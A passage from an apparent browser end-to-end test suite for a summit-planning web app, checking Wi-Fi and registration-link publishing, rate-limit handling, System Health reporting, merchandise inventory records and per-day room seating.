    expect(JSON.stringify(s.store['mymismo-alerts']) === JSON.stringify(alerts) && JSON.stringify(s.store['mymismo-slides']) === JSON.stringify(slides), 'the kept alerts or slide lists changed');
    noErrors(s.errs); await s.close();
  });

  /* 33. No MyMISMO page (CN-097, Nov 28, 2026): the menu item, its count and the Open Reports tile are gone,
     the reports route is never called, the Summit Wi-Fi is a section of the Resume and the Registration
     Link is on Registration, and what the page kept is left as it was */
  await check('MyMISMO: no MyMISMO page; Wi-Fi on the Resume, Registration Link on Registration', async () => {
    const calls = [];
    const s = await open(opts({ mymismo: async r => { calls.push(r.request().url()); return r.fulfill({ status: 404, contentType: 'application/json', body: '{}' }); } }));
    for (const sel of ['.hq nav button[data-hq="mm"]', '#app-mm', '#mm-rep-n', '#mm-rep-tile', '#mm-reports', '#mm-nx-go', '#mm-nx-at', '#mm-nx-take'])
      expect(!(await s.page.$(sel)), sel + ' is still on the page');
    const nav = await s.page.textContent('.hq nav');
    expect(!/MyMISMO/.test(nav), 'the left menu still says MyMISMO');
    const api = await s.page.evaluate(() => Object.keys(window.__mymismo));
    expect(!api.includes('reports') && !api.includes('SENDERS') && !api.includes('rep'), 'the attendee reports code is still there: ' + api.join());
    await s.page.evaluate(() => window.__hqGo('mm')); await s.page.waitForTimeout(500);
    expect(await s.page.evaluate(() => !document.getElementById('app-ros').hidden), 'an old link to the MyMISMO page did not land on the Run of Show');
    await s.page.evaluate(() => window.__hqGo('resume')); await s.page.waitForTimeout(2000);
    expect(await s.page.$('#rz-sec-wifi'), 'the Resume has no Summit Wi-Fi section');
    expect(/Not Set/.test(await s.page.textContent('#rz-sec-wifi')), 'the Summit Wi-Fi card does not say Not Set before a network is entered');
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(1500);
    expect(await s.page.$('#rg-next #mm-nx-reg'), 'Registration has no Registration Link box');
    expect(/MISMO Media/.test(await s.page.textContent('#rg-next')), 'the Registration Link card does not say announcing is in MISMO Media');
    await s.page.waitForTimeout(2500);
    expect(!calls.length, 'MyMISMO routes were called: ' + calls.join(' '));
    noErrors(s.errs); await s.close();
  });

  /* 34. Summit Wi-Fi (CN-044, Nov 25, 2026; on the Resume since CN-097): it reaches the public website agenda
     feed as summits.<id>.wifi {network, password, sponsor, note}, only once a network is entered */
  await check('MyMISMO: the Summit Wi-Fi reaches the website agenda once a network is entered', async () => {
    const s = await open(opts());
    const feed = () => (((s.store['feed-website-agenda'] || {}).doc || {}).summits || {});
    await openWifi(s);
    expect(await s.page.$('#mm-wifi'), 'the Summit Wi-Fi box does not open from the Resume');
    const put = async (k, v) => { await s.page.fill('#mm-wf-' + k, v); await s.page.$eval('#mm-wf-' + k, n => n.dispatchEvent(new Event('change', { bubbles: true }))); await s.page.waitForTimeout(1200); };
    /* a sponsor with no network publishes nothing */
    await put('sponsor', 'Factual Data');
    expect(!(feed().nola || {}).wifi, 'Wi-Fi was published before a network was entered: ' + JSON.stringify(feed().nola || {}).slice(0, 200));
    const kept = (((s.store['mymismo-wifi'] || {}).docs || {})['mymismo-wifi/nola']) || {};
    expect(kept.sponsor === 'Factual Data', 'the Wi-Fi box was not kept for the summit: ' + JSON.stringify(kept));
    await put('network', 'MISMO Summit');
    await put('password', 'sample-pass-1');
    await put('note', 'Accept the terms on the page that opens');
    let w = (feed().nola || {}).wifi;
    expect(w && JSON.stringify(w) === JSON.stringify({ network: 'MISMO Summit', password: 'sample-pass-1', sponsor: 'Factual Data', note: 'Accept the terms on the page that opens' }), 'the feed does not carry wifi {network, password, sponsor, note}: ' + JSON.stringify(w));
    expect(feed().nola.name && feed().nola.dates, 'a summit carrying only Wi-Fi has no name or dates');
    await s.page.evaluate(() => document.activeElement && document.activeElement.blur()); await s.page.waitForTimeout(800);
    expect(/On MyMISMO/.test(await s.page.textContent('#rz-sec-wifi')), 'the Summit Wi-Fi card does not say On MyMISMO');
    /* the General Sessions writer keeps it */
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(2000);
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    expect(feed().nola && feed().nola.grid && (feed().nola.wifi || {}).network === 'MISMO Summit', 'switching the week on lost the Wi-Fi');
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    expect(feed().nola && !feed().nola.grid && (feed().nola.wifi || {}).network === 'MISMO Summit', 'switching the week off took the Wi-Fi (or the summit) off');
    /* clearing the network takes wifi out; Undo (from another page) goes to the Resume and puts it back */
    await openWifi(s);
    await put('network', '');
    expect(!feed().nola, 'clearing the network did not take the Wi-Fi off: ' + JSON.stringify(feed().nola || {}).slice(0, 200));
    await s.page.evaluate(() => document.activeElement && document.activeElement.blur());
    await s.page.evaluate(() => window.__hqGo('ros')); await s.page.waitForTimeout(800);
    await s.page.evaluate(() => window.__hqUndo.undo()); await s.page.waitForTimeout(2500);
    w = (feed().nola || {}).wifi;
    expect(w && w.network === 'MISMO Summit' && w.password === 'sample-pass-1', 'Undo did not bring the Wi-Fi back: ' + JSON.stringify(w));
    expect(await s.page.evaluate(() => !document.getElementById('app-resume').hidden), 'Undo did not go to the Resume');
    await openWifi(s);
    expect(await s.page.$eval('#mm-wf-network', n => n.value) === 'MISMO Summit', 'the box does not show the network again after Undo');
    noErrors(s.errs); await s.close();
  });

  /* 35. Next Summit (CN-047, Nov 26, 2026; on Registration since CN-097): each summit's Registration Link
     reaches the public website agenda feed as the top-level upcoming. The announcement is MISMO Media's
     now (CN-098): whatever announced/announceAt is stored is carried as it is until CN-099 is Done.
     Tried on the summit after Winter 2027 (Spring, Salt Lake City). */
  await check('MyMISMO: the Next Summit reaches the website agenda as upcoming', async () => {
    const kept = { register: 'https://example.org/register/winter-2027', announced: '2027-01-12T16:40:00.000Z', announcedBy: 'jcritchley@mismo.org', announceAt: '2027-01-12T17:30:00.000Z', at: '2026-10-30T15:00:00.000Z', by: 'jcritchley@mismo.org' };
    const s = await open(opts({ store: { 'mymismo-next': { docs: { 'mymismo-next/nola': JSON.parse(JSON.stringify(kept)) } } } }));
    const doc = () => ((s.store['feed-website-agenda'] || {}).doc || {});
    const pick = v => s.page.evaluate(v => { const p = document.getElementById('venue-pick'); p.value = v; p.dispatchEvent(new Event('change', { bubbles: true })); }, v);
    const put = async (id, v) => { await s.page.fill(id, v); await s.page.$eval(id, n => n.dispatchEvent(new Event('change', { bubbles: true }))); await s.page.waitForTimeout(1500); };
    /* the dates are read the same way as summit-hq-data's attendee list */
    const dd = await s.page.evaluate(() => [window.__mymismo.summitDates('June 7–10, 2027'), window.__mymismo.summitDates('June 30 – July 3, 2027'), window.__mymismo.summitDates('TBD')]);
    expect(JSON.stringify(dd) === JSON.stringify([{ first: '2027-06-07', last: '2027-06-10' }, { first: '2027-06-30', last: '2027-07-03' }, null]), 'summit dates read wrong: ' + JSON.stringify(dd));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(2000);
    expect(await s.page.$('#rg-next #mm-nx-reg'), 'the Registration Link box is not on Registration');
    expect(!(await s.page.$('#mm-nx-go')) && !(await s.page.$('#mm-nx-at')) && !(await s.page.$('#mm-nx-take')), 'Announce Next Summit, Announce At or Take Back is still here');
    expect(!('upcoming' in doc()), 'upcoming was published with no Registration Link on the next summit: ' + JSON.stringify(doc().upcoming));
    await pick('slc'); await s.page.waitForTimeout(800);
    await put('#mm-nx-reg', 'www.example.org/spring');
    expect(!('upcoming' in doc()) && !((((s.store['mymismo-next'] || {}).docs || {})['mymismo-next/slc']) || {}).register, 'a link without https:// was saved or published');
    await put('#mm-nx-reg', 'https://example.org/register/spring-2027');
    let u = doc().upcoming;
    const want = { id: 'slc', name: '2027 Spring Summit', city: 'Salt Lake City', venue: 'Salt Lake Marriott Downtown at City Creek', dates: 'June 7–10, 2027',
      first: '2027-06-07', last: '2027-06-10', register: 'https://example.org/register/spring-2027', announced: kept.announced, announceAt: kept.announceAt };
    expect(JSON.stringify(u) === JSON.stringify(want), 'upcoming is not as the notice says (the stored announcement carried as it is):\n' + JSON.stringify(u));
    expect(!(doc().summits || {}).slc, 'the next summit was added to summits before its agenda');
    expect(/2027 Spring Summit/.test(await s.page.textContent('#rg-next')), 'the card does not say which Summit is going out');
    expect(s.puts.includes('feed-website-agenda'), 'the link did not rewrite the website agenda file (which starts the Website Agenda Kick)');
    /* the stored announcement is an archive: never changed here */
    expect(JSON.stringify(s.store['mymismo-next'].docs['mymismo-next/nola']) === JSON.stringify(kept), 'the stored announcement was changed: ' + JSON.stringify(s.store['mymismo-next'].docs['mymismo-next/nola']));
    /* the other writers keep it */
    await openWifi(s); await pick('nola'); await s.page.waitForTimeout(1500); await openWifi(s);
    await put('#mm-wf-network', 'MISMO Summit');
    expect(doc().upcoming && doc().upcoming.id === 'slc' && (doc().summits.nola || {}).wifi, 'the Wi-Fi writer dropped upcoming: ' + JSON.stringify(doc()).slice(0, 300));
    await s.page.evaluate(() => document.activeElement && document.activeElement.blur());
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(2000);
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    expect((doc().summits.nola || {}).grid && doc().upcoming && doc().upcoming.id === 'slc', 'switching the week on dropped upcoming');
    await s.page.click('#grid-web'); await s.page.waitForTimeout(5000);
    expect(doc().upcoming && doc().upcoming.id === 'slc', 'switching the week off dropped upcoming');
    /* clearing the link takes upcoming out; Undo (from another page) goes to Registration and puts it back */
    await s.page.evaluate(() => window.__hqGo('reg')); await pick('slc'); await s.page.waitForTimeout(800);
    await put('#mm-nx-reg', '');
    expect(!('upcoming' in doc()) && (doc().summits.nola || {}).wifi, 'clearing the link did not take upcoming out (or took the summit with it): ' + JSON.stringify(doc()).slice(0, 300));
    await s.page.evaluate(() => document.activeElement && document.activeElement.blur());
    await s.page.evaluate(() => window.__hqGo('ros')); await s.page.waitForTimeout(800);
    await s.page.evaluate(() => window.__hqUndo.undo()); await s.page.waitForTimeout(2500);
    expect(doc().upcoming && doc().upcoming.register === 'https://example.org/register/spring-2027', 'Undo did not bring the link back: ' + JSON.stringify(doc().upcoming));
    expect(await s.page.evaluate(() => !document.getElementById('app-reg').hidden), 'Undo did not go to Registration');
    noErrors(s.errs); await s.close();
  });

  /* CN-117 (Nov 29, 2026): every app shares the relay's GitHub allowance. Busy files are re-read
        every 2 minutes or more (3 idle), the rest every 15; nothing while the tab is hidden, one
        catch-up read when it shows; a rate-limit answer pauses relay calls for 5 minutes, and a
        save that hit it stays on the page and goes out after, never taken back */
  await check('GitHub\'s hourly limit: reads slow down and pause, a save waits and goes out after (CN-117)', async () => {
    let refuse = 0, gets = 0; const names = [];
    const s = await open(opts({ relay: (r, name, method) => {
      if (method === 'GET') { gets++; names.push(name); return false; }
      if (refuse > 0) { refuse--; return r.fulfill({ status: 429, contentType: 'application/json',
        body: JSON.stringify({ error: 'RATE_LIMITED', message: 'API rate limit exceeded for the relay' }) }).then(() => true); }
      return false; } }));
    const page = s.page;
    const cfg = await page.evaluate(() => window.__hqRelay.config);
    expect(cfg.POLL_MS >= 120000 && cfg.IDLE_POLL_MS >= 180000 && cfg.COOL_POLL_MS >= 15 * 60000 && cfg.LIMIT_PAUSE_MS === 5 * 60000,
      'read timings are too frequent: ' + JSON.stringify(cfg));
    const html = fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8');
    expect(!/setInterval\(\s*(?:\(\)\s*=>\s*)?(?:siCheck|remLoad|loadElectionsBoard|sync|run)\b/.test(html), 'a relay reader still runs on a bare timer instead of __hqEvery');
    /* once the page has settled (its first reads done), hidden: no reads at all; shown again: one catch-up read */
    await page.clock.runFor(90 * 1000); await page.waitForTimeout(2000);
    await page.evaluate(() => { window.__fakeHidden = true;
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => !!window.__fakeHidden });
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => window.__fakeHidden ? 'hidden' : 'visible' });
      document.dispatchEvent(new Event('visibilitychange')); });
    await page.waitForTimeout(500); let g0 = gets;
    await page.clock.runFor(5 * 60000); await page.waitForTimeout(1500);
    expect(gets === g0, (gets - g0) + ' relay reads were made while the tab was hidden: ' + names.slice(g0).join(', '));
    await page.evaluate(() => { window.__fakeHidden = false; document.dispatchEvent(new Event('visibilitychange')); });
    await page.waitForTimeout(2000);
    expect(gets > g0, 'showing the tab again did not catch up');
    /* a forced 429 on a save */
    refuse = 1;
    await page.evaluate(async () => { const db = await window.claude.use('db');
      db.doc('tasks/zz-limit').set({ task: 'Limit Task', owner: 'Test Person', status: 'Not Started', scope: 'This Summit Only' }).catch(() => { window.__limitRejected = true; }); });
    await page.waitForTimeout(2500);
    const mid = await page.evaluate(() => { const t = document.getElementById('hq-savestate'), R = window.__hqRelay;
      const d = R.files.ros && R.files.ros.view; return { limited: R.limited(), pending: R.pending(), toast: t && !t.hidden ? t.textContent : '',
        shown: !!(R.files.ros.pending || []).some(op => op.path === 'tasks/zz-limit'), rejected: !!window.__limitRejected }; });
    expect(!s.store.ros.docs['tasks/zz-limit'], 'the refused save was stored anyway');
    expect(mid.limited > 4 * 60000 && mid.limited <= 5 * 60000, 'the relay was not paused for 5 minutes: ' + mid.limited);
    expect(mid.pending && mid.shown && !mid.rejected, 'the change was not kept on the page: ' + JSON.stringify(mid));
    expect(/save shortly/.test(mid.toast) && !/taken back/.test(mid.toast), 'the quiet line did not say it will save shortly: ' + mid.toast);
    const health = await page.evaluate(() => { const r = window.__hqRelay; return r.limited() > 0; });
    expect(health, 'the pause ended too soon');
    /* during the pause: no relay calls at all */
    g0 = gets; const p0 = s.puts.length;
    await page.clock.runFor(4 * 60000); await page.waitForTimeout(1500);
    expect(gets === g0 && s.puts.length === p0, 'relay calls were made during the pause: ' + names.slice(g0).join(', ') + ', ' + (s.puts.length - p0) + ' saves');
    /* after it: the save goes out on its own */
    await page.clock.runFor(70 * 1000); await page.waitForTimeout(3000);
    expect(s.store.ros.docs['tasks/zz-limit'] && s.store.ros.docs['tasks/zz-limit'].task === 'Limit Task', 'the kept change was not saved after the pause');
    const end = await page.evaluate(() => { const t = document.getElementById('hq-savestate'); return { pending: window.__hqRelay.pending(), toast: t ? t.textContent : '' }; });
    expect(!end.pending && /All changes saved/.test(end.toast), 'after the pause: ' + JSON.stringify(end));
    noErrors(s.errs); await s.close();
  });

  /* CN-120 (Nov 30, 2026): background problems go on System Health, never on the page people work in */
  await check('Background problems show on System Health, not as pop-ups (CN-120)', async () => {
    let refuse = 0;
    const s = await open(opts({ relay: async (r, name, method) => {
      if (/\/member-360\//.test(r.request().url())) { await r.fulfill({ status: 500, contentType: 'application/json', body: '{"error":"BOOM"}' }); return true; }
      if (refuse && method !== 'GET') { refuse--; await r.fulfill({ status: 500, contentType: 'application/json', body: JSON.stringify({ error: 'GITHUB', gh: 404, message: 'Not Found' }) }); return true; }
      return false; } }));
    const { page } = s;
    /* something another script reports reaches System Health with what fixes it and since when */
    await page.evaluate(() => window.__hqBg.set('zz-feed', { title: 'Test Feed', level: 'bad', line: 'The test feed is overdue.', fix: 'Start the test job.' }));
    let rows = await page.evaluate(async () => (await window.__hqHealth.run()).rows.filter(r => r.bg));
    const zz = rows.find(r => r.key === 'bg:zz-feed');
    expect(zz && zz.level === 'bad' && zz.since && zz.fix === 'Start the test job.', 'a reported background problem did not reach System Health: ' + JSON.stringify(rows));
    await page.evaluate(() => window.__hqHealth.open()); await page.waitForTimeout(800);
    const panel = await page.evaluate(() => (document.querySelector('#hh-modal') || {}).innerText || '');
    expect(/Problem/i.test(panel) && /Test Feed/.test(panel) && /What fixes it/i.test(panel) && /Since /.test(panel), 'the System Health line is missing what, since or fix: ' + panel.slice(0, 400));
    await page.evaluate(() => { document.querySelector('#hh-modal .pst-hd .btn').click(); window.__hqBg.clear('zz-feed'); });
    expect(!(await page.evaluate(() => window.__hqHealth.last().rows.some(r => r.key === 'bg:zz-feed'))), 'a cleared problem stayed on System Health');
    /* a save refused by GitHub: the person is told calmly, with no relay, GitHub or key named */
    refuse = 1;
    await page.evaluate(async () => { const db = await window.claude.use('db');
      db.doc('tasks/zz-refused').set({ task: 'Refused Task', owner: 'Test Person', status: 'Not Started', scope: 'This Summit Only' }).catch(() => {}); });
    await page.waitForTimeout(2500);
    const t = await page.evaluate(() => { const e = document.getElementById('hq-savestate'); return e ? e.textContent : ''; });
    expect(/couldn.t be saved/.test(t) && !/relay|GitHub|key|repository|flow|feed|job/i.test(t), 'the save message names the background or is missing: ' + t);
    /* nothing pops up or sits across the page: no bar, no flow named in a fixed note */
    const pops = await page.evaluate(() => [...document.querySelectorAll('[role="alert"], #hh-bar')].filter(e => !e.hidden && e.offsetParent).map(e => e.innerText));
    expect(!pops.length, 'something popped up: ' + pops.join(' | '));
    /* Member 360 unreadable: Champion Codes says nothing about it; System Health has it */
    await page.evaluate(() => { location.hash = '#reg'; }); await page.waitForTimeout(3000);
    const note = await page.evaluate(() => [...document.querySelectorAll('.ch-note')].map(e => e.innerText).join(' '));
    expect(!/could not be read|Member 360 could/i.test(note), 'Champion Codes still shows a Member 360 read problem: ' + note);
    const m = await page.evaluate(() => (window.__hqBg.list().find(b => b.key === 'm360-champions') || null));
    expect(m && m.level === 'warn' && m.since && m.fix, 'the Member 360 read problem did not go to System Health: ' + JSON.stringify(m));
    /* the left-menu portal stamp never says changes are not copied */
    const stamp = await page.evaluate(() => (document.getElementById('rail-sync') || {}).innerText || '');
    expect(!/new changes?, not copied/i.test(stamp), 'the portal stamp still warns: ' + stamp);
    s.errs.length = 0; await s.close();
  });

  /* 47. The Trunk's Inventory (CN-138, approved by Jonna Dec 1, 2026): MISMO Media's counts read only; Bernie's
        Packed, Given Out and Returned each added to feed-trunk-merch in the notice's shape and never changed */
  await check('Trunk Inventory: MISMO Media counts, moves kept in feed-trunk-merch (CN-138)', async () => {
    const INV = { updatedAt: '2026-11-01T10:00:00.000Z', source: 'MISMO Media', items: [
      { id: 'polo-navy-l', name: 'Peter Millar Polo', kind: 'Polo', size: 'L', onHand: 20, inStorage: 15, inTrunk: 5, reorderAt: 10, low: false },
      { id: 'tote-navy', name: 'Tote Bag', kind: 'Bag', size: '', onHand: 6, inStorage: 6, inTrunk: 0, reorderAt: 8, low: true }] };
    let invWrites = 0;
    const store = { 'feed-trunk-merch': { updatedAt: '2026-10-20T12:00:00.000Z', moves: [
      { id: 'mv-old', item: 'polo-navy-l', qty: 2, kind: 'packed', summit: 'nola', at: '2026-10-20T12:00:00.000Z', by: 'Bernie Jordan', note: '' }] } };
    const s = await open(opts({ store, relay: async (r, name, method) => {
      if (!/\/marketing-hq\/data\/feed-merch-inventory/.test(r.request().url())) return false;
      if (method !== 'GET') { invWrites++; await r.fulfill({ status: 403, body: '{}' }); return true; }
      await r.fulfill({ contentType: 'application/json', body: JSON.stringify({ data: INV, sha: 'm1' }) }); return true; } }));
    const { page } = s;
    page.on('dialog', d => d.accept());
    await page.evaluate(() => window.__hqGo('trunk')); await page.waitForTimeout(3000);
    const nums = () => page.evaluate(() => [...document.querySelectorAll('#tki-body tbody tr')].map(tr => ({ id: tr.dataset.id,
      st: tr.querySelector('[data-c=storage]').innerText, tr: tr.querySelector('[data-c=trunk]').innerText, oh: tr.querySelector('[data-c=hand]').innerText,
      re: /Reorder/i.test(tr.querySelector('.ro').textContent) })));
    let n = await nums();
    expect(n.length === 2 && n[0].st === '15' && n[0].tr === '5' && n[0].oh === '20' && !n[0].re && n[1].re, 'the inventory did not show MISMO Media\'s counts and Reorder: ' + JSON.stringify(n));
    const head = await page.evaluate(() => [...document.querySelectorAll('#tki-body th')].map(t => t.innerText.trim()).join('|'));
    expect(/In Storage\|In the Trunk\|On Hand\|Reorder/i.test(head), 'the columns are not In Storage, In the Trunk, On Hand, Reorder: ' + head);
    const sid = await page.evaluate(() => document.getElementById('venue-pick').value);
    /* Packed 3 polos */
    await page.selectOption('#tki-item', 'polo-navy-l'); await page.fill('#tki-qty', '3'); await page.fill('#tki-note', 'For the registration desk');
    await page.click('#tki-rec button[data-kind=packed]'); await page.waitForTimeout(2500);
    let f = s.store['feed-trunk-merch'];
    expect(f && f.moves.length === 2 && f.moves[0].id === 'mv-old', 'the earlier move was not kept: ' + JSON.stringify(f));
    const m = f.moves[1];
    expect(JSON.stringify(Object.keys(m).sort()) === JSON.stringify(['at', 'by', 'id', 'item', 'kind', 'note', 'qty', 'summit']) && m.item === 'polo-navy-l' && m.qty === 3
      && m.kind === 'packed' && m.summit === sid && !isNaN(Date.parse(m.at)) && m.by === 'Test Person' && m.note === 'For the registration desk' && f.updatedAt,
      'the move is not in the notice\'s shape: ' + JSON.stringify(m));
    n = await nums();
    expect(n[0].st === '12' && n[0].tr === '8' && n[0].oh === '20', 'the numbers did not follow the Packed move: ' + JSON.stringify(n[0]));
    /* someone else records a move meanwhile; this page's next move keeps it */
    s.external('feed-trunk-merch', st => { st['feed-trunk-merch'] = Object.assign({}, st['feed-trunk-merch'], { moves: st['feed-trunk-merch'].moves.concat([
      { id: 'mv-other', item: 'tote-navy', qty: 1, kind: 'packed', summit: sid, at: '2026-11-01T13:00:00.000Z', by: 'Amy Moses', note: '' }]) }); });
    await page.fill('#tki-qty', '2'); await page.click('#tki-rec button[data-kind=used]'); await page.waitForTimeout(2500);
    await page.fill('#tki-qty', '1'); await page.click('#tki-rec button[data-kind=returned]'); await page.waitForTimeout(2500);
    f = s.store['feed-trunk-merch'];
    expect(f.moves.length === 5 && f.moves.some(x => x.id === 'mv-other') && f.moves[3].kind === 'used' && f.moves[4].kind === 'returned',
      'a teammate\'s move was lost or a move is missing: ' + JSON.stringify(f.moves.map(x => x.id + ':' + x.kind)));
    expect(f.moves.every(x => x.qty > 0 && ['packed', 'used', 'returned'].includes(x.kind)), 'a move has a bad qty or kind');
    /* Undo puts the Returned right with a new Packed move; nothing is taken out */
    await page.evaluate(() => window.__hqUndo.undo()); await page.waitForTimeout(2500);
    f = s.store['feed-trunk-merch'];
    expect(f.moves.length === 6 && f.moves[5].kind === 'packed' && f.moves[5].qty === 1 && /^Undo of/.test(f.moves[5].note), 'Undo did not add the opposite move: ' + JSON.stringify(f.moves[5]));
    n = await nums();
    /* polo: 15 + (-3 packed) + (-1 packed back) + 1 returned = 12 storage; 5 + 3 - 2 - 1 + 1 = 6 trunk; 20 - 2 = 18 on hand */
    expect(n[0].st === '12' && n[0].tr === '6' && n[0].oh === '18' && n[1].tr === '1', 'the numbers did not follow every move: ' + JSON.stringify(n));
    expect(/Recorded/i.test(await page.locator('#tki-moves').textContent()) && (await page.locator('#tki-moves li').count()) === f.moves.filter(x => x.summit === sid).length, 'the moves for this summit are not listed');
    /* a bad amount records nothing */
    await page.fill('#tki-qty', '0'); await page.click('#tki-rec button[data-kind=packed]'); await page.waitForTimeout(800);
    expect(s.store['feed-trunk-merch'].moves.length === 6 && /whole number/.test(await page.locator('#tki-msg').innerText()), 'a 0 was recorded');
    expect(!invWrites, 'MISMO Media\'s inventory was written to');
    /* both feeds on System Health */
    const rows = await page.evaluate(async () => (await window.__hqHealth.run()).rows.filter(r => r.key === 'inv-in' || r.key === 'inv-out').map(r => r.key + ':' + r.level + ':' + r.line));
    expect(rows.length === 2 && rows.every(r => /:ok:/.test(r)) && /2 items, 1 to reorder/.test(rows[0]) && /6 moves/.test(rows[1]), 'System Health does not show both feeds: ' + rows.join(' | '));
    noErrors(s.errs); await s.close();
  });

  /* 48. The Inventory both ways (CN-141, Jonna Dec 1, 2026): Bernie adds items with his counts here, and Amy's
        adds and takes in MISMO Media show here; everything added up from both records the same way */
  await check('Trunk Inventory both ways: Bernie\'s counts here, Amy\'s changes from MISMO Media (CN-141)', async () => {
    let INV = null;
    const s = await open(opts({ relay: async (r, name, method) => {
      if (!/\/marketing-hq\/data\/feed-merch-inventory/.test(r.request().url())) return false;
      if (!INV) { await r.fulfill({ status: 404, body: '{}' }); return true; }
      await r.fulfill({ contentType: 'application/json', body: JSON.stringify({ data: INV, sha: 'm1' }) }); return true; } }));
    const { page } = s;
    page.on('dialog', d => d.accept());
    await page.evaluate(() => window.__hqGo('trunk')); await page.waitForTimeout(3000);
    expect(/Add an Item/.test(await page.locator('#tki-body').innerText()), 'with nothing yet, the Inventory does not say to add an item');
    /* Bernie's starting count */
    await page.click('#tki-additem');
    await page.fill('#tki-nname', 'Peter Millar Polo'); await page.fill('#tki-nkind', 'Polo'); await page.fill('#tki-nsize', 'L');
    await page.fill('#tki-ncount', '24'); await page.fill('#tki-nre', '10');
    await page.click('#tki-newf button[type=submit]'); await page.waitForTimeout(2500);
    let f = s.store['feed-trunk-merch'];
    const it = f && f.items && f.items[0];
    expect(it && /^hq-/.test(it.id) && it.name === 'Peter Millar Polo' && it.kind === 'Polo' && it.size === 'L' && it.reorderAt === 10 && it.by === 'Test Person'
      && f.moves.length === 1 && f.moves[0].kind === 'count' && f.moves[0].qty === 24 && f.moves[0].item === it.id && f.moves[0].summit === '',
      'the new item and its starting count were not saved: ' + JSON.stringify(f));
    const nums = () => page.evaluate(() => [...document.querySelectorAll('#tki-body tbody tr')].map(tr => tr.dataset.id + ':' + tr.querySelector('[data-c=storage]').innerText + '/' + tr.querySelector('[data-c=trunk]').innerText + '/' + tr.querySelector('[data-c=hand]').innerText));
    expect((await nums())[0] === it.id + ':24/0/24', 'the starting count does not show: ' + (await nums()));
    /* Bernie packs 5 for the summit and takes 2 out of the inventory */
    await page.selectOption('#tki-item', it.id); await page.fill('#tki-qty', '5'); await page.click('#tki-rec button[data-kind=packed]'); await page.waitForTimeout(2000);
    await page.fill('#tki-qty', '2'); await page.click('#tki-rec button[data-kind=removed]'); await page.waitForTimeout(2000);
    expect((await nums())[0] === it.id + ':17/5/22', 'Packed and Taken Out did not follow: ' + (await nums()));
    /* MISMO Media publishes both records' sums and Amy's own changes: she adds 12 she ordered and a tote bag */
    f = s.store['feed-trunk-merch'];
    const pnow = await page.evaluate(() => Date.now());
    INV = { updatedAt: new Date(pnow + 60000).toISOString(), source: 'MISMO Media',
      items: [{ id: it.id, name: 'Peter Millar Polo', kind: 'Polo', size: 'L', onHand: 34, inStorage: 29, inTrunk: 5, reorderAt: 10, low: false },
              { id: 'tote', name: 'Tote Bag', kind: 'Bag', size: '', onHand: 30, inStorage: 30, inTrunk: 0, reorderAt: null, low: false }],
      moves: [{ id: 'mm-1', item: it.id, qty: 12, kind: 'added', summit: '', at: new Date(pnow - 2000).toISOString(), by: 'Amy Moses', note: 'New order' },
              { id: 'mm-2', item: 'tote', qty: 30, kind: 'count', summit: '', at: new Date(pnow - 1000).toISOString(), by: 'Amy Moses', note: '' }] };
    await page.click('#tki-refresh'); await page.waitForTimeout(2500);
    let n = await nums();
    expect(n.length === 2 && n.includes(it.id + ':29/5/34') && n.includes('tote:30/0/30'), 'Amy\'s changes from MISMO Media did not show: ' + n.join(' '));
    const txt = await page.locator('#tki-moves').innerText();
    expect(/Added 12 Peter Millar Polo \(L\), Amy Moses/.test(txt) && /in MISMO Media/.test(txt) && /Taken Out 2/.test(txt), 'the list does not show both sides\' changes: ' + txt.slice(0, 400));
    /* a recount here sets the total; MISMO Media reads it from the same record */
    await page.selectOption('#tki-item', 'tote'); await page.fill('#tki-qty', '28'); await page.click('#tki-rec button[data-kind=count]'); await page.waitForTimeout(2000);
    n = await nums();
    expect(n.includes('tote:28/0/28'), 'Count Is did not set the total: ' + n.join(' '));
    f = s.store['feed-trunk-merch'];
    expect(f.moves.length === 4 && f.moves[3].kind === 'count' && f.moves[3].qty === 28 && f.moves[3].item === 'tote', 'the recount was not saved: ' + JSON.stringify(f.moves[3]));
    /* Undo puts the count back */
    await page.evaluate(() => window.__hqUndo.undo()); await page.waitForTimeout(2000);
    n = await nums();
    expect(n.includes('tote:30/0/30') && s.store['feed-trunk-merch'].moves.length === 5, 'Undo did not count it back: ' + n.join(' '));
    /* a duplicate item is not added twice */
    await page.click('#tki-additem'); await page.fill('#tki-nname', 'peter millar polo'); await page.fill('#tki-nsize', 'L'); await page.fill('#tki-ncount', '3');
    await page.click('#tki-newf button[type=submit]'); await page.waitForTimeout(800);
    expect(s.store['feed-trunk-merch'].items.length === 1 && /already on the list/.test(await page.locator('#tki-msg').innerText()), 'the same item was added twice');
    const h = await page.evaluate(async () => (await window.__hqHealth.run()).rows.filter(r => r.key === 'inv-in').map(r => r.level + ':' + r.line).join(''));
    expect(/^ok:/.test(h) && /Amy’s changes \(2\) are added in/.test(h), 'System Health does not show Amy\'s changes coming in: ' + h);
    noErrors(s.errs); await s.close();
  });

  /* 49. A room's seats by day (Jonna, Dec 2, 2026): La Salle A holds 180 in rounds on Monday and
        50 in a Double U on Wednesday and Thursday — each day's own count, used by the checks */
  await check('A room can hold a different number of seats each day', async () => {
    const s = await open(opts());
    const { page } = s;
    for (let i = 0; i < 40 && !(await page.evaluate(() => !!window.__scheduleLoaded)); i++) await page.waitForTimeout(500);
    await page.evaluate(() => window.__hqGo('grid')); await page.waitForTimeout(3000);
    const boxes = await page.$$eval('.info-seats', els => els.map(e => e.getAttribute('aria-label')));
    expect(boxes.length > 0, 'no seats box beside the day set-ups');
    /* the first room and day that has one */
    const lab = boxes[0];
    const box = page.locator('.info-seats[aria-label="' + lab + '"]');
    const chart = await box.getAttribute('placeholder');
    await box.fill('180'); await box.press('Enter'); await page.waitForTimeout(1200);
    const again = page.locator('.info-seats[aria-label="' + lab + '"]');
    expect(await again.inputValue() === '180' && /hand/.test(await again.getAttribute('class')), 'the day\'s seats did not stay: ' + lab);
    const opt = await again.evaluate(e => e.parentNode.querySelector('.info-setup option:checked').textContent);
    expect(/180$/.test(opt), 'the set-up does not show the day\'s seats: ' + opt);
    /* the capacity checks, At a Glance and the resume read it */
